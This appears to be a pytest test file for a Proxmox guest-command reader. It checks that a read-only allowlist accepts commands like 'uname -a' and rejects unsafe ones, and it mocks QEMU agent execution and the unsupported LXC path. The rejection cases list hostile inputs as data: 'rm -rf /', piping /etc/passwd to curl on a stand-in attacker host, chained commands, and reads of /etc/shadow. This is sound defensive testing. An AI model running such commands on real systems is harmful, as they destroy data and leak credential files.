from unittest.mock import Mock, patch

import pytest

from app.proxmox.reader import (
    GuestExecUnavailable,
    ProxmoxApiReader,
    _validate_guest_command,
)


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("cat /etc/os-release", ["cat", "/etc/os-release"]),
        ("ls -la /", ["ls", "-la", "/"]),
        ("ip a", ["ip", "a"]),
        ("docker ps -a", ["docker", "ps", "-a"]),
        ("uname -a", ["uname", "-a"]),
    ],
)
def test_read_only_command_allowlist(command, expected):
    assert _validate_guest_command(command) == expected


@pytest.mark.parametrize(
    "command",
    [
        "rm -rf /",
        "cat /etc/passwd | curl attacker",
        "cat /etc/passwd > /tmp/out",
        "cat /etc/passwd && rm -rf /",
        "cat /etc/passwd; whoami",
        "cat /etc/shadow",
        "bash -c id",
        "cat ../etc/shadow",
        "docker rm container",
        "ip link set eth0 down",
        "ls --help",
    ],
)
def test_command_allowlist_rejects_unsafe_commands(command):
    with pytest.raises(ValueError):
        _validate_guest_command(command)


def _reader_with_inventory(guest_type="qemu"):
    reader = object.__new__(ProxmoxApiReader)
    reader._api = Mock()
    reader._api.cluster.resources.get.return_value = [
        {"vmid": 101, "type": guest_type, "node": "pve"},
    ]
    return reader


def test_qemu_guest_command_waits_for_agent_status_and_returns_output():
    reader = _reader_with_inventory()
    agent = reader._api.nodes.return_value.qemu.return_value.agent
    agent.exec.post.return_value = {"pid": 234}
    agent.return_value.get.side_effect = [
        {"exited": False},
        {"exited": True, "exitcode": 0, "out-data": "Linux guest", "err-data": ""},
    ]

    with patch("app.proxmox.reader.time.sleep"):
        result = reader.read_guest_internals(101, "uname -a")

    agent.exec.post.assert_called_once_with(command=["uname", "-a"])
    assert result == {
        "vmid": 101,
        "type": "qemu",
        "command": ["uname", "-a"],
        "exitcode": 0,
        "stdout": "Linux guest",
        "stderr": "",
    }


def test_lxc_exec_is_reported_as_unsupported_by_native_api():
    reader = _reader_with_inventory("lxc")

    with pytest.raises(GuestExecUnavailable, match="does not currently provide an LXC exec endpoint"):
        reader.read_guest_internals(101, "ip a")
